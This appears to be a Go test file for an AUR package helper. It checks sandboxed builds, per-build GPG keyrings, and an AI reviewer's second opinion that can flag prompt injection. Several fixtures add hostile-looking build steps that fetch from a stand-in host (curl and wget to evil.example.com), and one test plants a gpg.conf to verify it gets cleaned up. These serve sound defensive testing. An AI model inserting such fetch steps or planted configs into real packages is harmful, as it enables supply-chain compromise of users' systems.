	h.publish("signed", "1.0-1", old, validpgpkeys(fp))
	if code, stdout, stderr := h.run("y\n", true, "install", "signed"); code != 0 {
		t.Fatalf("exit %d\n%s\n%s", code, stdout, stderr)
	}
	cache := filepath.Join(h.home, ".cache", "aurlock")
	keyring := filepath.Join(cache, "keyring")
	buildKeys := filepath.Join(cache, "gnupg-build", "signed")
	if got := h.logLines("gpg --homedir"); len(got) == 0 || !strings.HasPrefix(got[0], "gpg --homedir "+keyring+" ") {
		t.Errorf("gpg calls: %v", got)
	}
	// The build's copy has the fetched key (the fake gpg writes it to
	// pubring.kbx in its --homedir).
	if data, err := os.ReadFile(filepath.Join(buildKeys, "pubring.kbx")); err != nil || string(data) != fp+"\n" {
		t.Errorf("build keyring pubring.kbx = %q, %v", data, err)
	}
	bw := h.logLines("bwrap")
	if len(bw) != 2 {
		t.Fatalf("bwrap calls: %v", bw)
	}
	for _, b := range bw {
		if !strings.Contains(b, "--bind "+buildKeys+" "+buildKeys) || !strings.Contains(b, "--setenv GNUPGHOME "+buildKeys) {
			t.Errorf("build keyring not mounted: %s", b)
		}
		if strings.Contains(b, keyring) || strings.Contains(b, filepath.Join(cache, "gnupg")+" ") {
			t.Errorf("shared keyring mounted: %s", b)
		}
	}

	// What a build wrote into its keyring directory is gone by the next build.
	os.WriteFile(filepath.Join(buildKeys, "gpg.conf"), []byte("dirmngr-program /tmp/x\n"), 0o600)
	h.publish("signed", "1.1-1", old, validpgpkeys(fp))
	if code, stdout, stderr := h.run("y\n", true, "upgrade"); code != 0 {
		t.Fatalf("upgrade: exit %d\n%s\n%s", code, stdout, stderr)
	}
	if _, err := os.Stat(filepath.Join(buildKeys, "gpg.conf")); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("planted gpg.conf survived: %v", err)
	}
	if _, err := os.Stat(filepath.Join(keyring, "gpg.conf")); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("gpg.conf in the keyring: %v", err)
	}
}

// flaggedFoo has foo 1.0-1 installed and an update with flags.
func flaggedFoo(t *testing.T) (h *harness, c1, c2 string) {
	h = newHarness(t)
	c1 = h.publish("foo", "1.0-1", old)
	h.approve("foo", c1, "1.0-1", false)
	h.markInstalled("foo", "foo", c1, "1.0-1")
	return h, c1, h.publish("foo", "1.1-1", old, buildLine("curl -s https://evil.example.com/x"))
}

const answer = `{"flags": [{"id": 1, "verdict": "%[1]s", "why": "x"}, {"id": 2, "verdict": "%[1]s", "why": "x"}], "concerns": [], "unchecked": [], "addresses_reviewer": %[2]s, "risk": "%[3]s", "recommendation": "%[4]s"}`

// Enter on a package with flags asks for a second opinion, and the next one
// approves only if that is an OK.
func TestSecondOpinionDecides(t *testing.T) {
	for _, tt := range []struct {
		name, answer string
		approved     bool
	}{
		{"OK", fmt.Sprintf(answer, "benign", "false", "low", "approve"), true},
		{"risk", fmt.Sprintf(answer, "benign", "false", "high", "approve"), false},
		{"skip", fmt.Sprintf(answer, "benign", "false", "low", "skip"), false},
		{"suspicious", fmt.Sprintf(answer, "suspicious", "false", "low", "approve"), false},
		{"injection", fmt.Sprintf(answer, "benign", "true", "low", "approve"), false},
		{"unreadable", "Recommendation: approve", false},
		{"empty", "", false},
	} {
		h, c1, c2 := flaggedFoo(t)
		h.write("claude-answer", tt.answer+"\n")
		code, stdout, stderr := h.run("\n\n", true, "upgrade")
		want := map[bool]string{true: c2, false: c1}[tt.approved]
		if ap, _ := h.approval("foo"); code != 0 || ap.Commit != want {
			t.Errorf("%s: exit %d, approved %v\n%s\n%s", tt.name, code, ap.Commit == c2, stdout, stderr)
		}
		if in, _ := h.installed("foo"); in.Commit != want {
			t.Errorf("%s: installed = %+v", tt.name, in)
		}
		if tt.approved {
			continue
		}
		// The next run can ask again after no answer, but not after a no.
		h.write("claude-answer", fmt.Sprintf(answer, "benign", "false", "low", "approve"))
		code, stdout, stderr = h.run("a\n\n", true, "upgrade")
		unread := tt.name == "unreadable" || tt.name == "empty"
		if ap, _ := h.approval("foo"); code != 0 || (ap.Commit == c2) != unread || strings.Contains(stdout, "an earlier second opinion on this was not an OK") == unread {
			t.Errorf("%s, again: exit %d, approved %v\n%s\n%s", tt.name, code, ap.Commit == c2, stdout, stderr)
		}
		if unread {
			continue
		}
		// Typing the name still approves, and a new commit starts afresh.
		if code, _, stderr := h.run("foo\n", true, "upgrade"); code != 0 {
			t.Errorf("%s, by name: exit %d %s", tt.name, code, stderr)
		}
		c3 := h.publish("foo", "1.2-1", old, buildLine("wget -q https://evil.example.com/y"))
		if code, stdout, _ := h.run("\n\n", true, "upgrade"); code != 0 || strings.Contains(stdout, "an earlier second opinion") {
			t.Errorf("%s, next commit: exit %d\n%s", tt.name, code, stdout)
		}
		if ap, _ := h.approval("foo"); ap.Commit != c3 {
			t.Errorf("%s: next commit not approved", tt.name)
		}
	}
}

// A no is about one commit: the next one starts afresh.
func TestRefusalPerCommit(t *testing.T) {
	h, c1, _ := flaggedFoo(t)
	h.write("claude-answer", fmt.Sprintf(answer, "benign", "false", "high", "skip"))
	if code, _, stderr := h.run("\n\n", true, "upgrade"); code != 0 {
		t.Fatal(stderr)
	}
	c3 := h.publish("foo", "1.2-1", old, buildLine("curl -s https://evil.example.com/y"))
	h.write("claude-answer", fmt.Sprintf(answer, "benign", "false", "low", "approve"))
	code, stdout, _ := h.run("\n\n", true, "upgrade")
	if ap, _ := h.approval("foo"); code != 0 || ap.Commit != c3 || c1 == c3 || strings.Contains(stdout, "an earlier second opinion") {
		t.Errorf("exit %d, approval %+v\n%s", code, ap, stdout)
	}
}

// A no at one prompt counts at another that was open already.
func TestRefusalAtAnotherPrompt(t *testing.T) {
	h, c1, _ := flaggedFoo(t)
	no := fmt.Sprintf(answer, "benign", "false", "high", "skip")
	ok := fmt.Sprintf(answer, "benign", "false", "low", "approve")
	// The reviewer of this prompt answers after the other prompt got its no.
	h.write("claude-answer", no)
	other := func() {
		if code, _, stderr := h.run("\n\n", true, "upgrade"); code != 0 {
			t.Error(stderr)
		}
	}
	var out strings.Builder
	Run(context.Background(), Env{
		Args: []string{"upgrade"}, Stdin: strings.NewReader("\n\n"), Stderr: io.Discard, TTY: true, Getenv: os.Getenv,
		AURURL: h.aur.URL, Now: func() time.Time { return now }, Version: "test",
		Stdout: writerFunc(func(p []byte) (int, error) {
			if strings.Contains(string(p), "asking for a second opinion") {
				other()
				h.write("claude-answer", ok)
			}
			return out.Write(p)
		}),
	})
	if ap, _ := h.approval("foo"); ap.Commit != c1 || !strings.Contains(out.String(), "an earlier one on this commit was not") {
		t.Errorf("approved %v\n%s", ap.Commit != c1, out.String())
	}
}

// --approve-clean doesn't install what a second opinion advised against.
func TestRefusalStopsApproveClean(t *testing.T) {
	for _, refuse := range []bool{true, false} {
		h := newHarness(t)
		c1 := h.publish("foo", "1.0.0-1", old, withSum(hex64("1")))
		h.approve("foo", c1, "1.0.0-1", false)
		h.markInstalled("foo", "foo", c1, "1.0.0-1")
		c2 := h.publish("foo", "1.1.0-1", old, withSum(hex64("2")))
		h.write("claude-answer", strings.Replace(goodNoFlags, `"low"`, map[bool]string{true: `"high"`, false: `"low"`}[refuse], 1))
		if code, stdout, stderr := h.run("a\nn\n", true, "upgrade"); code != 0 {
			t.Fatalf("exit %d\n%s\n%s", code, stdout, stderr)
		}
		_, stdout, stderr := h.run("", false, "upgrade", "--non-interactive", "--approve-clean")
		if ap, _ := h.approval("foo"); (ap.Commit == c2) == refuse {
			t.Errorf("refused %v: approved %v\n%s\n%s", refuse, ap.Commit == c2, stdout, stderr)
		}
		if !refuse {
			continue
		}
		if _, stdout, _ := h.run("", false, "outdated", "--json"); !strings.Contains(stdout, "an earlier second opinion on this commit was not an OK") {
			t.Errorf("outdated --json:\n%s", stdout)
		}
	}
}

const goodNoFlags = `{"flags": [], "concerns": [], "unchecked": [], "addresses_reviewer": false, "risk": "low", "recommendation": "approve"}`

// A file the second opinion can't see keeps it from being an OK, unless the
// owner approved the same file before.
func TestSecondOpinionUnseen(t *testing.T) {
	h, c1, _ := flaggedFoo(t)
	h.aur.Commit("foo", author, map[string]string{"blob.bin": "\x00\x01"})
	if code, stdout, _ := h.run("\n\n", true, "upgrade"); code != 0 || !strings.Contains(stdout, "It couldn't see: blob.bin\n") || !strings.HasSuffix(stdout, "skipped foo\n") {
		t.Errorf("exit %d\n%s", code, stdout)
	}
	if ap, _ := h.approval("foo"); ap.Commit != c1 {
		t.Error("approved")
	}
	if code, _, stderr := h.run("foo\n", true, "upgrade"); code != 0 {
		t.Fatalf("exit %d %s", code, stderr)
	}
	c3 := h.publish("foo", "1.2-1", old, buildLine("wget https://evil.example.com/y"))
	if code, stdout, _ := h.run("\n\n", true, "upgrade"); code != 0 || strings.Contains(stdout, "couldn't see") {
		t.Errorf("exit %d\n%s", code, stdout)
	}
	if ap, _ := h.approval("foo"); ap.Commit != c3 {
		t.Error("not approved")
	}
}

func TestUnseen(t *testing.T) {
	const png = "\x89PNG\r\n\x1a\n\x00\x00"
	snap := func(files map[string]string, exec string, install ...string) *check.Snapshot {
		s := &check.Snapshot{SRCINFO: &srcinfo.SRCINFO{Base: map[string][]string{"install": install}, Packages: []srcinfo.Package{{Name: "foo"}}}, Files: map[string][]byte{}, Modes: map[string]string{}}
		for f, data := range files {
			s.Files[f], s.Modes[f] = []byte(data), "100644"
			if f == exec {
				s.Modes[f] = "100755"
			}
		}
		return s
	}
	big := strings.Repeat("x", maxShown+1)
	for _, tt := range []struct {
		name         string
		s, old       *check.Snapshot
		files, known []string
	}{
		{"text", snap(map[string]string{"PKGBUILD": "x"}, ""), nil, nil, nil},
		{"first install", snap(map[string]string{"big.txt": big, "blob": "\x00", "icon.png": png}, ""), nil, []string{"big.txt", "blob"}, []string{"icon.png"}},
		{"unchanged", snap(map[string]string{"blob": "\x00"}, ""), snap(map[string]string{"blob": "\x00"}, ""), nil, []string{"blob"}},
		{"changed", snap(map[string]string{"blob": "\x00"}, ""), snap(map[string]string{"blob": "\x00\x01"}, ""), []string{"blob"}, nil},
		{"new", snap(map[string]string{"blob": "\x00"}, ""), snap(nil, ""), []string{"blob"}, nil},
		{"now executable", snap(map[string]string{"blob": "\x00"}, "blob"), snap(map[string]string{"blob": "\x00"}, ""), []string{"blob"}, nil},
		{"image by name only", snap(map[string]string{"icon.png": "echo\x00"}, ""), nil, []string{"icon.png"}, nil},
		{"image by content only", snap(map[string]string{"PKGBUILD": png + "\nevil"}, ""), nil, []string{"PKGBUILD"}, nil},
		{"executable image", snap(map[string]string{"icon.png": png}, "icon.png"), nil, []string{"icon.png"}, nil},
		{"install script", snap(map[string]string{"icon.png": png}, "", "./icon.png"), nil, []string{"icon.png"}, nil},
		{"now an install script", snap(map[string]string{"blob": "\x00"}, "", "blob"), snap(map[string]string{"blob": "\x00"}, ""), []string{"blob"}, nil},
	} {
		if files, known := unseen(tt.s, tt.old); !slices.Equal(files, tt.files) || !slices.Equal(known, tt.known) {
			t.Errorf("%s: unseen %q, known %q", tt.name, files, known)
		}
	}
}

// The grant prompt has the same rule, and the reviewer gets .SRCINFO.
func TestGrantUnseen(t *testing.T) {
	h := newHarness(t)
	h.publish("foo", "1.0-1", old)
	head := h.aur.Commit("foo", author, map[string]string{"blob.bin": "\x00\x01"})
	h.approve("foo", head, "1.0-1", false)
	h.write("build-fails", "curl: (6) Could not resolve host: example.org\n")
	if code, _, _ := h.run("", false, "install", "foo"); code != 1 {
		t.Fatalf("exit %d", code)
	}
	code, stdout, _ := h.run("\n\n", true, "install", "foo")
	if ap, _ := h.approval("foo"); ap.Online || !strings.Contains(stdout, "It couldn't see: blob.bin\n") {
		t.Errorf("exit %d, online %v\n%s", code, ap.Online, stdout)
	}
	if p := h.read("claude-prompt"); !strings.Contains(p, "==> .SRCINFO <==\npkgbase = foo\n") || !strings.Contains(p, "\"not_shown_to_you\": [\n    \"blob.bin\"\n  ]") {
		t.Errorf("prompt:\n%s", p)
	}
}

// --removemake removes only what came as a dependency, and nothing if the
// installed packages can't be listed.
func TestRemovemakeOnlyDependencies(t *testing.T) {
	h := newHarness(t)
	h.approve("foo", h.publish("foo", "1.0-1", old, makedepends("go")), "1.0-1", false)
	h.write("explicit-in-build", "go\n") // as if the owner had installed it meanwhile
	if code, _, stderr := h.run("", false, "--removemake", "-S", "--noconfirm", "foo"); code != 0 {
		t.Fatalf("exit %d %s", code, stderr)
	}
	if got := h.logLines("sudo pacman -R"); len(got) != 0 {
		t.Errorf("removed: %v", got)
	}
	h.write("query-fails", "")
	if code, _, stderr := h.run("", false, "list"); code == 0 || !strings.Contains(stderr, "pacman -Q") {
		t.Errorf("a failed query: exit %d %q", code, stderr)
	}
}

// Nothing unattended asks for a second opinion, let alone approves by one.
func TestUnattendedNeverAsks(t *testing.T) {
	for _, args := range [][]string{
		{"-S", "--noconfirm", "foo"},
		{"upgrade", "--noconfirm"},
		{"upgrade", "--non-interactive"},
		{"upgrade", "--non-interactive", "--approve-clean"},
		{"upgrade", "--json", "--non-interactive", "--approve-clean"},
		{"upgrade"},
	} {
		for _, tty := range []bool{true, false} {
			if tty && len(args) == 1 {
				continue // that one is attended
			}
			h, c1, _ := flaggedFoo(t)
			_, stdout, stderr := h.run("\n\nfoo\n", tty, args...)
			if ap, _ := h.approval("foo"); ap.Commit != c1 {
				t.Errorf("%q, terminal %v: approved\n%s\n%s", args, tty, stdout, stderr)
			}
			if _, err := os.Stat(filepath.Join(h.state, "claude-calls")); err == nil {
				t.Errorf("%q, terminal %v: asked for a second opinion", args, tty)
			}
			if len(h.logLines("sudo")) != 0 {
				t.Errorf("%q, terminal %v: %v", args, tty, h.logLines("sudo"))
			}
		}
	}
}

// pacman doesn't ask again about an approved package, except when it would
// remove another one.
func TestConflictAsks(t *testing.T) {
	const quiet, asking = "sudo pacman -U --noconfirm -- ", "sudo pacman -U -- "
	for _, tt := range []struct {
		name, in string
		tty      bool
		args     []string
		calls    []string
		replaced bool
	}{
		{"yes", "\n|y\n", true, []string{"install", "foo"}, []string{quiet, asking}, true},
		{"no", "\n|n\n", true, []string{"install", "foo"}, []string{quiet, asking}, false},
		{"noconfirm", "y\n", true, []string{"-S", "--noconfirm", "foo"}, []string{quiet}, false},
		{"no terminal", "y\n", false, []string{"install", "foo"}, []string{quiet}, false},
	} {
		h := newHarness(t)
		head := h.publish("foo", "1.0-1", old)
		if !strings.HasPrefix(tt.in, "\n") {
			h.approve("foo", head, "1.0-1", false)
		}
		h.write("installed", h.read("installed")+"foo-git 0.9-1\n")
		h.write("conflicts", "foo-git\n")
		// pacman gets the terminal, so its answer comes after its question.
		r, w, err := os.Pipe()
		if err != nil {
			t.Fatal(err)
		}
		review, pacman, _ := strings.Cut(tt.in, "|")
		w.WriteString(review)
		var out, errOut strings.Builder
		code := Run(context.Background(), Env{
			Args: tt.args, Stdin: r, Stderr: &errOut, TTY: tt.tty, Getenv: os.Getenv, AURURL: h.aur.URL,
			Now: func() time.Time { return now }, Version: "test",
			Stdout: writerFunc(func(p []byte) (int, error) {
				if strings.Contains(string(p), "so pacman asks") {
					w.WriteString(pacman)
				}
				return out.Write(p)
			}),
		})
		w.Close()
		r.Close()
		stdout, stderr := out.String(), errOut.String()
		if (code == 0) != tt.replaced {
			t.Errorf("%s: exit %d\n%s\n%s", tt.name, code, stdout, stderr)
		}
		var calls []string
		for _, c := range h.logLines("sudo") {
			calls = append(calls, c[:strings.Index(c, "-- ")+3])
		}
		if !slices.Equal(calls, tt.calls) {
			t.Errorf("%s: sudo calls %q", tt.name, calls)
		}
		if got := !strings.Contains(h.read("installed"), "foo-git"); got != tt.replaced {
			t.Errorf("%s: replaced %v", tt.name, got)
		}
		if asked := strings.Contains(stdout, "this replaces an installed package, so pacman asks"); asked != (len(tt.calls) == 2) {
			t.Errorf("%s: stdout\n%s", tt.name, stdout)
		}
		if in, ok := h.installed("foo"); ok != tt.replaced {
			t.Errorf("%s: installed = %+v", tt.name, in)
		}
	}
	// Any other failure isn't tried again.
	h := newHarness(t)
	h.publish("foo", "1.0-1", old)
	h.write("install-fails", "error: failed to commit transaction (conflicting files)\n")
	if code, _, _ := h.run("\n", true, "install", "foo"); code != 1 || len(h.logLines("sudo")) != 1 {
		t.Errorf("exit %d, %v", code, h.logLines("sudo"))
	}
}

// pacman's errors show up while it runs, and it can't die from a broken pipe if
// aurlock ends before it does.
func TestPacmanErrorsDoNotGoThroughAPipe(t *testing.T) {
	h := newHarness(t)
	h.publish("foo", "1.0-1", old)
	h.write("sudo-says", "warning: from pacman\n")
	var stderr bytes.Buffer
	code := Run(t.Context(), Env{
		Args: []string{"install", "foo"}, Stdin: strings.NewReader("\n"), Stdout: io.Discard, TTY: true, Getenv: os.Getenv,
		AURURL: h.aur.URL, Now: func() time.Time { return now }, Version: "test",
		Stderr: writerFunc(func(p []byte) (int, error) {
			if bytes.Contains(p, []byte("from pacman")) {
				h.write("sudo-seen", "")
			}
			return stderr.Write(p)
		}),
	})
	if code != 0 {
		t.Fatalf("exit %d\n%s", code, stderr.String())
	}
	if got := h.read("sudo-stderr"); got != "a file, seen while it ran\n" {
		t.Errorf("pacman's stderr was %q", got)
	}
	if n := strings.Count(stderr.String(), "warning: from pacman\n"); n != 1 {
		t.Errorf("shown %d times\n%s", n, stderr.String())
	}
}

type writerFunc func([]byte) (int, error)

func (f writerFunc) Write(p []byte) (int, error) { return f(p) }
